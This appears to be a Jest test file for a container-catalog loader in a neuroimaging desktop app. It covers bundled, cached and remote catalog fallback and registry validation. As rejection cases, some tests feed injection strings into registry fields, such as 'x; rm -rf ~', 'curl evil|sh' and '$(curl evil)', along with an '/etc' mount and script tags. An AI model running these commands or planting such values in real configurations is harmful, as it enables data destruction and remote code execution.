import * as fs from 'fs';
import * as os from 'os';
import * as path from 'path';
import {
  ContainerCatalog,
  createContainerCatalog,
  IContainerCatalogOptions
} from '../config/containerCatalog';

// Each test gets a fresh temp dir holding:
//   bundled/<id>.yml   the app's bundled fallback
//   cache/container-catalog.json
// and a fake fetch that returns whatever `remote` holds (or throws).

const HOUR = 60 * 60 * 1000;

const entry = (overrides: Record<string, unknown> = {}) => ({
  title: 'neurodesk',
  description: 'Neuroimaging tools.',
  registry: 'docker.io/vnmd/neurodesktop',
  defaultVersion: '2026-09-23',
  containerName: 'neurodeskapp',
  volumeMount: 'neurodesk-home',
  defaultStorageMount: 'neurodesktop-storage',
  ...overrides
});

// A domains.json body giving each domain the launch fields shown.
const doc = (containers: Record<string, unknown>) =>
  JSON.stringify({
    schemaVersion: 1,
    domains: Object.fromEntries(
      Object.entries(containers).map(([id, container]) => [
        id,
        {
          source_repositories: ['NeuroDesk/neurocontainers'],
          ...(container as object)
        }
      ])
    )
  });

const BUNDLED_YML = `title: neurodesk
defaultVersion: 2026-01-01
registry: docker.io/vnmd/neurodesktop
containerName: neurodeskapp
volumeMount: neurodesk-home
defaultStorageMount: neurodesktop-storage
description: |
  Bundled description.
`;

let dir: string;
let bundledDir: string;
let cacheFile: string;
let remote: string | Error;
let fetchCalls: number;
let clock: number;

function writeBundled(files: Record<string, string>) {
  for (const [name, text] of Object.entries(files)) {
    fs.writeFileSync(path.join(bundledDir, name), text);
  }
}

function writeCache(containers: Record<string, unknown>, fetchedAt: number) {
  fs.mkdirSync(path.dirname(cacheFile), { recursive: true });
  fs.writeFileSync(
    cacheFile,
    JSON.stringify({
      fetchedAt,
      schemaVersion: 1,
      domains: containers
    })
  );
}

function makeCatalog(options: Partial<IContainerCatalogOptions> = {}) {
  return new ContainerCatalog({
    url: 'https://catalog.test/domains.json',
    bundledDir,
    cacheFile,
    appVersion: '2.1.0',
    now: () => clock,
    fetchText: async () => {
      fetchCalls++;
      if (remote instanceof Error) throw remote;
      return remote;
    },
    ...options
  });
}

beforeEach(() => {
  dir = fs.mkdtempSync(path.join(os.tmpdir(), 'catalog-test-'));
  bundledDir = path.join(dir, 'bundled');
  cacheFile = path.join(dir, 'cache', 'container-catalog.json');
  fs.mkdirSync(bundledDir);
  writeBundled({ 'neurodesk.yml': BUNDLED_YML });
  remote = new Error('offline');
  fetchCalls = 0;
  clock = 1_000_000_000;
});

afterEach(() => {
  fs.rmSync(dir, { recursive: true, force: true });
});

describe('startup snapshot (no network)', () => {
  it('uses bundled files when there is no cache', () => {
    const catalog = makeCatalog();
    expect(catalog.getSource()).toBe('bundled');
    expect(catalog.getEntry('neurodesk')).toMatchObject({
      defaultVersion: '2026-01-01',
      description: 'Bundled description.'
    });
    expect(fetchCalls).toBe(0);
  });

  it('names bundled entries by file name, and skips non-yaml files', () => {
    writeBundled({
      'lite.yaml': BUNDLED_YML.replace(
        'title: neurodesk',
        'title: lite'
      ).replace('containerName: neurodeskapp', 'containerName: liteapp'),
      'README.md': BUNDLED_YML.replace('neurodeskapp', 'extraapp')
    });
    expect(makeCatalog().getIds()).toEqual(['lite', 'neurodesk']);
  });

  it('skips an invalid or unparseable bundled file but keeps the others', () => {
    writeBundled({
      'bad.yml': BUNDLED_YML.replace(
        'registry: docker.io/vnmd/neurodesktop',
        'registry: "x; rm -rf ~"'
      ),
      'broken.yml': 'title: [unclosed'
    });
    expect(makeCatalog().getIds()).toEqual(['neurodesk']);
  });

  it('can recover from a missing bundle by fetching the catalog', async () => {
    const catalog = makeCatalog({ bundledDir: path.join(dir, 'nope') });
    remote = doc({ neurodesk: entry() });
    await catalog.refresh();
    expect(catalog.getEntries()).toEqual([entry()]);
  });

  it.each([
    ['not JSON', '{oops'],
    [
      'wrong schemaVersion',
      JSON.stringify({
        fetchedAt: 1,
        schemaVersion: 9,
        domains: { other: entry() }
      })
    ],
    ['missing fetchedAt', doc({ neurodesk: entry() })],
    [
      'no valid entries',
      JSON.stringify({
        fetchedAt: 1,
        schemaVersion: 1,
        domains: { x: { title: '<b>' } }
      })
    ]
  ])('falls back to bundled when the cache is %s', (_label, text) => {
    fs.mkdirSync(path.dirname(cacheFile), { recursive: true });
    fs.writeFileSync(cacheFile, text);
    expect(makeCatalog().getEntry('neurodesk').defaultVersion).toBe(
      '2026-01-01'
    );
  });

  it('revalidates stale cache entries after a downgrade and keeps the ones still usable', () => {
    writeCache(
      {
        neurodesk: entry({ defaultVersion: 'cached' }),
        evil: entry({ registry: 'vnmd/x;curl evil|sh', containerName: 'evil' }),
        next: entry({ minAppVersion: '3.0.0', containerName: 'future' })
      },
      0
    );
    const catalog = makeCatalog();
    expect(catalog.getIds()).toEqual(['neurodesk']);
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('cached');
    expect(fetchCalls).toBe(0);
  });
});

describe('refresh', () => {
  it('returns the refreshed entries in ID order even after an offline restart', async () => {
    const updated = entry({ defaultVersion: '2026-10-01' });
    const lite = entry({ title: 'lite', containerName: 'liteapp' });
    remote = doc({ neurodesk: updated, lite });
    const catalog = makeCatalog();
    await catalog.refresh();
    expect(catalog.getSource()).toBe('remote');
    expect(catalog.getEntries()).toEqual([lite, updated]);

    remote = new Error('offline');
    const restarted = makeCatalog();
    expect(restarted.getSource()).toBe('cache');
    expect(restarted.getEntries()).toEqual([lite, updated]);
    expect(fs.readdirSync(path.dirname(cacheFile))).toEqual([
      'container-catalog.json'
    ]);
  });

  it('refreshes at the cache expiry and starts a new TTL from the successful fetch', async () => {
    writeCache({ neurodesk: entry({ defaultVersion: 'cached' }) }, clock);
    const catalog = makeCatalog();
    remote = doc({ neurodesk: entry({ defaultVersion: 'new' }) });

    clock += HOUR - 1;
    await catalog.refresh();
    expect(fetchCalls).toBe(0);
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('cached');

    clock++;
    await catalog.refresh();
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('new');
    clock += HOUR - 1;
    await catalog.refresh();
    await makeCatalog().refresh();
    expect(fetchCalls).toBe(1);
  });

  it('allows a forced refresh of a fresh cache and a retry after a failed fetch', async () => {
    writeCache({ neurodesk: entry({ defaultVersion: 'cached' }) }, clock);
    const catalog = makeCatalog();
    await catalog.refresh({ force: true });
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('cached');
    remote = doc({ neurodesk: entry({ defaultVersion: 'retry' }) });
    await catalog.refresh({ force: true });
    expect(fetchCalls).toBe(2);
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('retry');
  });

  it('shares one in-flight fetch and makes the result available to both callers', async () => {
    let respond!: (text: string) => void;
    const fetchText = jest.fn(
      () =>
        new Promise<string>(resolve => {
          respond = resolve;
        })
    );
    const catalog = makeCatalog({ fetchText });
    const first = catalog.refresh();
    const second = catalog
      .refresh()
      .then(() => catalog.getEntry('neurodesk').defaultVersion);
    expect(fetchText).toHaveBeenCalledTimes(1);
    respond(doc({ neurodesk: entry({ defaultVersion: 'shared' }) }));
    await expect(second).resolves.toBe('shared');
    await first;
  });

  describe('keeps the current snapshot when the whole document is unusable', () => {
    beforeEach(() => {
      writeCache({ neurodesk: entry({ defaultVersion: 'stale' }) }, 0);
    });

    it.each([
      ['the network fails', new Error('ENOTFOUND')],
      ['the body is not JSON', '<html>502</html>'],
      [
        'the schemaVersion is newer',
        JSON.stringify({
          schemaVersion: 2,
          domains: { neurodesk: entry() }
        })
      ],
      [
        'no domain has launch fields',
        JSON.stringify({
          schemaVersion: 1,
          domains: { neuroimaging: { source_repositories: ['A/b'] } }
        })
      ],
      ['no entry is usable', doc({ newone: entry({ title: '<script>' }) })]
    ])('%s', async (_label, body) => {
      remote = body;
      const catalog = makeCatalog();
      await catalog.refresh();
      expect(catalog.getSource()).toBe('cache');
      expect(catalog.getEntry('neurodesk').defaultVersion).toBe('stale');
      expect(makeCatalog().getEntry('neurodesk').defaultVersion).toBe('stale');
    });
  });

  describe('per-entry fallback', () => {
    it('merges valid updates with the last usable versions and persists only those choices', async () => {
      const saved = entry({ defaultVersion: 'saved' });
      const pinned = entry({ containerName: 'pinned', defaultVersion: 'old' });
      const fresh = entry({ containerName: 'lite', defaultVersion: 'new' });
      writeCache(
        {
          neurodesk: saved,
          pinned,
          removed: entry({ containerName: 'removed' })
        },
        0
      );
      remote = doc({
        neurodesk: entry({ registry: 'vnmd/$(curl evil)' }),
        pinned: { ...pinned, minAppVersion: '3.0.0', defaultVersion: 'future' },
        lite: fresh,
        unsafe: entry({ containerName: 'unsafe', volumeMount: '/etc' }),
        next: entry({ containerName: 'next', minAppVersion: '9.0.0' })
      });

      const catalog = makeCatalog();
      await catalog.refresh();
      for (const snapshot of [catalog, makeCatalog()]) {
        expect(snapshot.getIds()).toEqual(['lite', 'neurodesk', 'pinned']);
        expect(snapshot.getEntries()).toEqual([fresh, saved, pinned]);
      }
    });

    it('recovers a bundled entry missing from the cache alongside a valid update', async () => {
      writeCache({ lite: entry({ containerName: 'liteapp' }) }, 0);
      remote = doc({
        neurodesk: entry({ containerName: 'bad name' }),
        lite: entry({ containerName: 'liteapp', defaultVersion: 'updated' })
      });
      const catalog = makeCatalog();
      await catalog.refresh();
      expect(catalog.getEntry('neurodesk').defaultVersion).toBe('2026-01-01');
      expect(catalog.getEntry('lite').defaultVersion).toBe('updated');
    });
  });

  describe('one containerName per domain', () => {
    it('keeps the first domain in ID order when two share a containerName', async () => {
      remote = doc({
        neuroimaging: entry(),
        microscopy: entry({ title: 'microscopy' })
      });
      const catalog = makeCatalog();
      await catalog.refresh();
      expect(catalog.getIds()).toEqual(['microscopy']);
    });

    it('applies to the cache as well', () => {
      writeCache(
        { neuroimaging: entry(), microscopy: entry({ title: 'microscopy' }) },
        clock
      );
      expect(makeCatalog().getIds()).toEqual(['microscopy']);
    });
  });

  describe('domains.json shape', () => {
    it('falls back for a domain that is not an object', async () => {
      writeCache({ neurodesk: entry({ defaultVersion: 'good' }) }, 0);
      remote = JSON.stringify({
        schemaVersion: 1,
        domains: {
          neurodesk: 'oops',
          lite: {
            ...entry({ title: 'lite', containerName: 'liteapp' })
          }
        }
      });
      const catalog = makeCatalog();
      await catalog.refresh();
      expect(catalog.getEntry('neurodesk').defaultVersion).toBe('good');
      expect(catalog.getEntry('lite').containerName).toBe('liteapp');
    });

    it('does not copy pipeline fields such as source_repositories and eessi_stacks', async () => {
      remote = JSON.stringify({
        schemaVersion: 1,
        domains: {
          neurodesk: {
            source_repositories: ['NeuroDesk/neurocontainers'],
            eessi_stacks: ['2025.06'],
            eessiCatalogUrl:
              'https://apps-catalog.scigetorg.workers.dev/neuroimaging/eessi.json',
            ...entry()
          },
          preclinical: {
            source_repositories: ['NeuroDesk/neurocontainers'],
            eessi_stacks: ['2025.06'],
            eessiCatalogUrl:
              'https://apps-catalog.scigetorg.workers.dev/preclinical/eessi.json'
          }
        }
      });
      const catalog = makeCatalog();
      await catalog.refresh();
      expect(catalog.getIds()).toEqual(['neurodesk']);
      const cached = JSON.parse(fs.readFileSync(cacheFile, 'utf8'));
      expect(cached.domains.neurodesk).not.toHaveProperty(
        'source_repositories'
      );
      expect(cached.domains.neurodesk).not.toHaveProperty('eessi_stacks');
      expect(catalog.getEntry('neurodesk').eessiCatalogUrl).toBe(
        'https://apps-catalog.scigetorg.workers.dev/neuroimaging/eessi.json'
      );
    });
  });

  it('still updates the snapshot when the cache cannot be written', async () => {
    const blocked = path.join(dir, 'file-not-dir');
    fs.writeFileSync(blocked, '');
    remote = doc({ neurodesk: entry({ defaultVersion: 'new' }) });
    const catalog = makeCatalog({
      cacheFile: path.join(blocked, 'container-catalog.json')
    });
    await catalog.refresh();
    expect(catalog.getEntry('neurodesk').defaultVersion).toBe('new');
  });
});

describe('createContainerCatalog', () => {
  const create = (env: NodeJS.ProcessEnv) =>
    createContainerCatalog({
      appVersion: '2.1.0',
      bundledDir,
      cacheDir: path.join(dir, 'cache'),
      env
    });

  it('uses a local development registry without reading or overwriting the normal cache', async () => {
    writeCache({ neurodesk: entry({ defaultVersion: 'cached' }) }, clock);
    const file = path.join(dir, 'local.json');
    const registry = '127.0.0.1:5000/test/desktop';
    fs.writeFileSync(file, doc({ dev: entry({ registry }) }));
    const catalog = create({ NEURODESK_CATALOG_URL: file });
    expect(catalog.getSource()).toBe('bundled');
    await catalog.refresh();
    expect(catalog.getEntry('dev').registry).toBe(registry);
    const normal = create({});
    expect(normal.getIds()).toEqual(['neurodesk']);
    expect(normal.getEntry('neurodesk').defaultVersion).toBe('cached');
  });

  it('validates the override like any remote catalog', async () => {
    const file = path.join(dir, 'local.json');
    fs.writeFileSync(file, doc({ local: entry({ registry: 'a;b' }) }));
    const catalog = create({ NEURODESK_CATALOG_URL: file });
    await catalog.refresh();
    expect(catalog.getIds()).toEqual(['neurodesk']);
    expect(catalog.getSource()).toBe('bundled');
  });
});

describe('registry check', () => {
  const foreign = 'ghcr.io/someone-else/neurodesktop';
  const trusted = 'docker.io/vnmd/neurodesktop';
  it('keeps the bundled entry when the hosted one is refused', async () => {
    remote = doc({ neurodesk: entry({ registry: foreign }) });
    const catalog = makeCatalog();
    await catalog.refresh();
    expect(catalog.getEntry('neurodesk')).toMatchObject({
      registry: trusted,
      defaultVersion: '2026-01-01'
    });
    expect(fs.readFileSync(cacheFile, 'utf8')).not.toContain(foreign);
  });

  it('rejects a new registry and a registry change without losing unrelated updates', async () => {
    writeCache({ neurodesk: entry({ defaultVersion: 'cached' }) }, 0);
    remote = doc({
      neurodesk: entry({ registry: foreign }),
      other: entry({ registry: foreign, containerName: 'other' }),
      lite: entry({ containerName: 'liteapp' })
    });
    const catalog = makeCatalog();
    await catalog.refresh();
    expect(catalog.getIds()).toEqual(['lite', 'neurodesk']);
    expect(catalog.getEntry('neurodesk')).toMatchObject({
      registry: trusted,
      defaultVersion: 'cached'
    });
    expect(fs.readFileSync(cacheFile, 'utf8')).not.toContain(foreign);
  });

  it('is on for the catalog that the app uses', () => {
    writeCache({ neurodesk: entry({ registry: foreign }) }, clock);
    const catalog = createContainerCatalog({
      appVersion: '2.1.0',
      bundledDir,
      cacheDir: path.dirname(cacheFile),
      env: {}
    });
    expect(catalog.getEntry('neurodesk').registry).toBe(trusted);
  });

  it('drops only the refused cached entry', () => {
    writeCache(
      {
        neurodesk: entry(),
        other: entry({ registry: foreign, containerName: 'other' })
      },
      clock
    );
    const catalog = makeCatalog();
    expect(catalog.getSource()).toBe('cache');
    expect(catalog.getIds()).toEqual(['neurodesk']);
  });

  it('refuses a bundled entry', () => {
    writeBundled({ 'neurodesk.yml': BUNDLED_YML.replace(trusted, foreign) });
    expect(makeCatalog().getIds()).toEqual([]);
  });
});
